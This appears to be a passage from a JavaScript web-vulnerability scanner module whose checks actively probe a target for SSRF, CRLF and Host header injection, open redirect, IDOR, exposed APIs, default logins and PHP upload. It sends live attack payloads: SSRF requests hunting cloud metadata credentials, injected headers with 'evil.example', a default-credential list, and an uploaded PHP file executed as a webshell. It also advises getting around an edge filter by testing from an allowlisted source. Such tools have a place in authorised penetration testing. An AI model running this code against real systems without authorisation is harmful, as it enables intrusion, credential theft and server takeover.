              note: `rung "${probe.rung.id}" produced ${probe.res.status} → off-site Location`,
              evidence: { status: probe.res.status, location: probe.found.location },
              chain: ['open redirect → oauth token theft', 'open redirect → phishing'],
            });
          }
        }
        if (blocked > 0) return ctx.report({ status: 'blocked', severity: 'Med', title: 'Open redirect', note: blockedNote(ctx, { blocked, tried, passed: tried - blocked }, 'redirect') });
        return ctx.report({ status: 'not-vulnerable', severity: 'Med', title: 'Open redirect', note: `${points.length} candidate(s) tested, target rejected or forced same-host` });
      },
    },
    {
      id: 'ssrf',
      title: 'Server-side request forgery',
      severity: 'High',
      async run(ctx) {
        const points = (ctx.state.points || []).filter((p) => URL_HINTS.test(p.param) || /(fetch|proxy|preview|image|webhook)/i.test(pathOf(p.url))).slice(0, 6);
        if (!points.length) return ctx.report({ status: 'skipped', severity: 'High', title: 'Server-side request forgery', note: 'no URL-shaped parameter name' });
        const port = ctx.base.port || (ctx.base.protocol === 'https:' ? 443 : 80);
        const ownTitle = (/<title[^>]*>([\s\S]*?)<\/title>/i.exec(ctx.state.entryBody || '') || [])[1]?.trim() || '';
        const ownSnippet = String(ctx.state.entryBody || '').replace(/\s+/g, ' ').slice(0, 60).trim();
        const looksLikeSelf = (body) => (ownTitle && body.includes(ownTitle)) || (ownSnippet.length > 20 && body.includes(ownSnippet));
        let blocked = 0;
        let tried = 0;
        for (const point of points) {
          const baselineSsrF = await send(ctx, point, 'http://127.0.0.1:1/');
          const baseLen = baselineSsrF.ok ? (baselineSsrF.body || '').length : 0;
          const probe = await walk(ctx, {
            className: 'ssrf',
            point,
            build: (rung) => rung.wrap(String(port)),
            verify: (res) => {
              const body = res.body || '';
              /* The page's own title is present in every response; a self-fetch
                 only counts when the body grew beyond the baseline. */
              if (looksLikeSelf(body) && body.length > baseLen + 200) return { kind: 'loopback-fetch', title: ownTitle || 'entry page' };
              if (/"instanceId"|ami-id|iam\/security-credentials/.test(body)) return { kind: 'cloud-metadata' };
              if (/redis_version|role:master/.test(body)) return { kind: 'redis' };
              return null;
            },
          });
          blocked += probe.blocked;
          tried += probe.tried;
          if (probe.status === 'proven') {
            return ctx.report({
              status: 'proven',
              severity: probe.found.kind === 'cloud-metadata' ? 'Critical' : 'High',
              title: `SSRF in "${point.param}" (${probe.found.kind})`,
              endpoint: probe.res.url,
              param: point.param,
              payload: probe.rung.wrap(String(port)),
              note: `rung "${probe.rung.id}" made the server fetch a resource the client cannot reach`,
              evidence: { rung: probe.rung.id, signal: probe.found, snippet: util.snippet(probe.res.body, probe.found.title || 'instanceId', 200) },
              chain: probe.found.kind === 'cloud-metadata' ? ['ssrf → cloud credentials'] : ['ssrf → internal network access'],
            });
          }
        }
        if (blocked > 0) return ctx.report({ status: 'blocked', severity: 'High', title: 'Server-side request forgery', note: blockedNote(ctx, { blocked, tried, passed: tried - blocked }, 'SSRF') });
        return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'Server-side request forgery', note: `${points.length} candidate(s) tested, no server-side fetch observed` });
      },
    },
    {
      id: 'crlf',
      title: 'CRLF / header injection',
      severity: 'Med',
      async run(ctx) {
        const points = (ctx.state.points || []).slice(0, 6);
        if (!points.length) return ctx.report({ status: 'skipped', severity: 'Med', title: 'CRLF / header injection', note: 'no points' });
        const marker = 'nxcrlf';
        for (const point of points) {
          const payload = `x\r\nX-${marker}: ${marker}`;
          const res = await send(ctx, point, payload);
          if (!res.ok) continue;
          if (res.waf.blocked) continue;
          if (String(res.headers[`x-${marker}`] || '').includes(marker) || String(res.headers['set-cookie'] || '').includes(marker)) {
            return ctx.report({
              status: 'proven',
              severity: 'Med',
              title: `CRLF injection in "${point.param}"`,
              endpoint: res.url,
              param: point.param,
              payload,
              note: 'the injected header name/value appears in the response headers',
              evidence: { headers: res.headers },
              chain: ['crlf → response splitting / cache poisoning'],
            });
          }
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'Med', title: 'CRLF / header injection', note: 'no injected header materialised' });
      },
    },
    {
      id: 'host-header',
      title: 'Host header injection',
      severity: 'Med',
      async run(ctx) {
        const evil = 'evil.example';
        const res = await ctx.get('/', { headers: { Host: evil } });
        if (!res.ok) return ctx.report({ status: 'error', note: res.error });
        if (res.waf.blocked) return ctx.report({ status: 'blocked', severity: 'Med', title: 'Host header injection', note: 'request blocked by the edge filter' });
        const body = res.body || '';
        const location = res.location || '';
        const reflected = body.includes(evil) || location.includes(evil);
        if (reflected) {
          return ctx.report({
            status: 'proven',
            severity: 'Med',
            title: 'Host header reflected',
            endpoint: res.url,
            note: location.includes(evil) ? 'the injected Host reaches the Location header' : 'the injected Host is echoed into the page (absolute links / JS origin)',
            evidence: { location, snippet: util.snippet(body, evil, 160) },
            chain: ['host header → password reset poisoning', 'host header → cache poisoning'],
          });
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'Med', title: 'Host header injection', note: 'injected Host not reflected' });
      },
    },
    {
      id: 'methods',
      title: 'HTTP method handling',
      severity: 'Low',
      async run(ctx) {
        const allow = await ctx.request('/', { method: 'OPTIONS' });
        const trace = await ctx.request('/', { method: 'TRACE' });
        const allowed = String(allow.headers.allow || allow.headers['access-control-allow-methods'] || '');
        const traceOpen = trace.ok && trace.status === 200 && /TRACE \/|message\/http/i.test(trace.body || '');
        if (traceOpen) {
          return ctx.report({
            status: 'proven', severity: 'Low', title: 'TRACE enabled', endpoint: ctx.url('/'),
            note: 'the server echoes the request (Cross-Site Tracing)',
            evidence: { status: trace.status, snippet: (trace.body || '').slice(0, 160) },
          });
        }
        return ctx.report({
          status: 'not-vulnerable', severity: 'Low', title: 'HTTP method handling',
          note: allowed ? `Allow: ${allowed}` : 'TRACE refused, no unusual methods advertised',
          evidence: { allow: allowed, traceStatus: trace.status },
        });
      },
    },
    {
      id: 'idor',
      title: 'IDOR (numeric identifier sweep)',
      severity: 'Med',
      async run(ctx) {
        const points = (ctx.state.points || []).filter((p) => /^\d+$/.test(String(p.baseParams[p.param] || ''))).slice(0, 5);
        if (!points.length) return ctx.report({ status: 'skipped', severity: 'Med', title: 'IDOR (numeric identifier sweep)', note: 'no numeric parameter value in the surface' });
        for (const point of points) {
          const id = Number(point.baseParams[point.param]);
          const a = await send(ctx, point, String(id));
          const b = await send(ctx, point, String(id + 1));
          if (!a.ok || !b.ok || a.waf.blocked || b.waf.blocked) continue;
          if (a.status !== 200 || b.status !== 200) continue;
          const ta = textOf(a.body);
          const tb = textOf(b.body);
          if (ta === tb) continue;
          const similarity = ta.length && tb.length ? Math.min(ta.length, tb.length) / Math.max(ta.length, tb.length) : 0;
          if (similarity > 0.5) {
            return ctx.report({
              status: 'proven',
              severity: 'Med',
              title: `Sequential object access in "${point.param}"`,
              endpoint: b.url,
              param: point.param,
              payload: `${id} → ${id + 1}`,
              note: `both IDs returned 200 with ${(similarity * 100).toFixed(0)}% structural similarity and different content; confirm ownership rules before reporting`,
              confidence: 'likely',
              evidence: { idA: id, idB: id + 1, lengthA: ta.length, lengthB: tb.length, similarity: Number(similarity.toFixed(2)) },
              chain: ['idor → mass data exposure'],
            });
          }
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'Med', title: 'IDOR (numeric identifier sweep)', note: `${points.length} numeric parameter(s) tested, no cross-object read` });
      },
    },
    {
      id: 'api',
      title: 'Exposed API endpoints',
      severity: 'Med',
      async run(ctx) {
        const body = String(ctx.state.entryBody || '');
        const paths = [...new Set([...body.matchAll(/["'`](\/(?:api|rest|graphql|v\d)\/[A-Za-z0-9_\-./{}$:]+)/g)].map((m) => m[1]))].slice(0, 8);
        if (!paths.length) return ctx.report({ status: 'skipped', severity: 'Med', title: 'Exposed API endpoints', note: 'no API paths referenced in the entry page' });
        const found = [];
        for (const path of paths) {
          const res = await ctx.get(path.replace(/\$\{[^}]+\}|\{[^}]+\}/g, '1'));
          if (!res.ok || res.waf.blocked || res.status !== 200) continue;
          let json = null;
          try { json = JSON.parse(res.body); } catch (_) { /* not json */ }
          if (json && typeof json === 'object') found.push({ path, keys: Object.keys(json).slice(0, 8) });
        }
        if (!found.length) return ctx.report({ status: 'not-vulnerable', severity: 'Med', title: 'Exposed API endpoints', note: `${paths.length} candidate path(s), none returned JSON` });
        return ctx.report({
          status: 'proven',
          severity: 'Med',
          title: `API endpoints returning JSON (${found.length})`,
          endpoint: ctx.url(found[0].path),
          note: found.map((f) => f.path).join(', '),
          confidence: 'likely',
          evidence: { found },
          chain: ['api exposure → data harvesting'],
        });
      },
    },
    {
      id: 'login',
      title: 'Login form (default creds / lockout)',
      severity: 'High',
      async run(ctx) {
        const form = (util.extractForms(ctx.state.entryBody || '', ctx.target) || []).find((f) => f.inputs.some((i) => /password/i.test(i.type)));
        const loginPoint = (ctx.state.points || []).find((p) => p.source === 'form' && /pass|pwd/i.test(p.param));
        if (!form && !loginPoint) return ctx.report({ status: 'skipped', severity: 'High', title: 'Login form', note: 'no password field on the entry page' });

        const action = form ? form.action : loginPoint.url;
        const fields = form ? Object.fromEntries(form.inputs.map((i) => [i.name, i.value || ''])) : { ...loginPoint.baseParams };
        const userField = Object.keys(fields).find((name) => /user|email|login|name/i.test(name)) || 'username';
        const passField = Object.keys(fields).find((name) => /pass|pwd/i.test(name)) || 'password';
        const pairs = [['admin', 'admin'], ['admin', 'password'], ['admin', '123456'], ['test', 'test'], ['user', 'password']];
        const failures = [];
        for (const [username, password] of pairs) {
          if (ctx.session.budget.used >= ctx.session.budget.max) break;
          const page = await ctx.get(action);
          const tokenFields = {};
          for (const input of util.extractForms(page.body || '', action).flatMap((f) => f.inputs)) {
            if (/hidden/i.test(input.type) && input.name) tokenFields[input.name] = input.value || '';
          }
          const payload = { ...fields, ...tokenFields, [userField]: username, [passField]: password };
          const res = await ctx.request(action, { method: form && form.method === 'POST' ? 'POST' : 'GET', form: payload });
          if (!res.ok) continue;
          if (res.waf.blocked) { failures.push({ username, blocked: true }); continue; }
          const text = textOf(res.body);
          const rejected = /invalid|incorrect|failed|wrong|denied|try again|not found/i.test(text);
          const success = /logout|sign out|dashboard|welcome,|my account|profile/i.test(text) ||
            (res.status >= 300 && res.status < 400 && !/login|signin|auth/i.test(res.location || ''));
          failures.push({ username, rejected, success, status: res.status });
          if (success && !rejected) {
            return ctx.report({
              status: 'proven',
              severity: 'High',
              title: `Default credentials accepted (${username})`,
              endpoint: action,
              payload: `${username}:${password}`,
              note: `login form accepted a common credential pair after ${failures.length} attempt(s); no lockout observed`,
              evidence: { attempts: failures.length, credential: `${username}:${password}` },
              chain: ['default creds → authenticated access'],
            });
          }
        }
        const blocked = failures.filter((f) => f.blocked).length;
        return ctx.report({
          status: blocked ? 'blocked' : 'not-vulnerable',
          severity: 'High',
          title: 'Login form (default creds / lockout)',
          note: blocked ? `${blocked}/${failures.length} attempts blocked by the edge filter` : `${failures.length} common credential pairs rejected; no lockout observed, so a wordlist run is still viable`,
          evidence: { attempts: failures },
        });
      },
    },
    {
      id: 'upload',
      title: 'File upload',
      severity: 'Critical',
      intrusive: true,
      async run(ctx) {
        const forms = util.extractForms(ctx.state.entryBody || '', ctx.target);
        const form = forms.find((f) => f.inputs.some((i) => /file/i.test(i.type)));
        if (!form) return ctx.report({ status: 'skipped', severity: 'Critical', title: 'File upload', note: 'no file input on the entry page' });
        const name = `nx_${ctx.marker('up')}.php`;
        const marker = ctx.marker('NXUP');
        const tokenFields = {};
        for (const input of form.inputs) if (/hidden/i.test(input.type) && input.name) tokenFields[input.name] = input.value || '';
        const parts = [
          ...Object.entries(tokenFields).map(([key, value]) => ({ name: key, value })),
          { name: 'uploaded', filename: name, contentType: 'application/x-php', data: `<?php echo "${marker}"; ?>` },
          { name: 'Upload', value: 'Upload' },
        ];
        const res = await ctx.request(form.action, { method: 'POST', multipart: parts });
        if (!res.ok) return ctx.report({ status: 'error', note: res.error });
        if (res.waf.blocked) return ctx.report({ status: 'blocked', severity: 'Critical', title: 'File upload', note: 'upload body blocked by the edge filter' });
        const dir = new URL(form.action);
        const candidates = [
          new URL(name, dir.pathname.endsWith('/') ? dir : new URL('./', dir)).toString(),
          ctx.url(`/uploads/${name}`), ctx.url(`/upload/${name}`), ctx.url(`/files/${name}`), ctx.url(`/media/${name}`),
        ];
        for (const candidate of candidates) {
          const run = await ctx.get(candidate, { allowCrossHost: true });
          if (run.ok && !run.waf.blocked && (run.body || '').includes(marker)) {
            return ctx.report({
              status: 'proven',
              severity: 'Critical',
              title: 'Uploaded PHP executes — webshell RCE',
              endpoint: candidate,
              payload: name,
              note: 'the uploaded file is served and executed; the marker in the body is the proof',
              evidence: { file: name, response: (run.body || '').slice(0, 160) },
              chain: ['upload → webshell → host takeover'],
            });
          }
        }
        const accepted = /success|uploaded|saved|complete/i.test(textOf(res.body));
        return ctx.report({
          status: accepted ? 'proven' : 'not-vulnerable',
          severity: accepted ? 'Med' : 'Critical',
          title: accepted ? 'File upload accepted (execution not confirmed)' : 'File upload',
          endpoint: form.action,
          payload: name,
          note: accepted ? 'the upload was accepted; the file was not reachable at the guessed paths — locate the served path to confirm impact' : 'upload rejected',
          confidence: accepted ? 'likely' : 'heuristic',
          evidence: { accepted, status: res.status },
        });
      },
    },
    ],

  chains(results) {
    const by = Object.fromEntries((results || []).map((r) => [r.id, r]));
    const proven = (id) => by[id] && by[id].status === 'proven';
    const out = [];
    if (proven('upload') && by.upload.title === 'Uploaded PHP executes — webshell RCE') {
      out.push({ name: 'Webshell', impact: 'Critical', steps: ['file upload', 'PHP executed from the web root', 'remote command execution'] });
    }
    if (proven('ssrf')) {
      out.push({ name: 'Internal access', impact: 'High', steps: ['SSRF', 'reach loopback / metadata', 'credential or service access'] });
    }
    if (proven('lfi') && proven('upload')) {
      out.push({ name: 'LFI to RCE', impact: 'High', steps: ['file inclusion', 'read session/log files', 'inject PHP', 'execute'] });
    }
    if (proven('open-redirect') && proven('login')) {
      out.push({ name: 'Credential phishing', impact: 'Med', steps: ['open redirect on the trusted domain', 'login lure', 'credential capture'] });
    }
    if (proven('xss') && proven('headers')) {
      out.push({ name: 'Session theft', impact: 'High', steps: ['XSS', 'no CSP / missing cookie hardening', 'session hijack'] });
    }
    if (proven('idor') || proven('api')) {
      out.push({ name: 'Data harvesting', impact: 'Med', steps: ['enumerable identifiers or open API', 'bulk read', 'PII exposure'] });
    }
    const blocked = (results || []).filter((r) => r.status === 'blocked').map((r) => r.id);
    if (blocked.length) out.push({ name: 'Coverage gap', impact: 'Info', steps: [`edge filter blocked: ${blocked.join(', ')}`, 're-test from an allowlisted source or an internal vector'] });
    return out;
  },
};

module.exports = suite;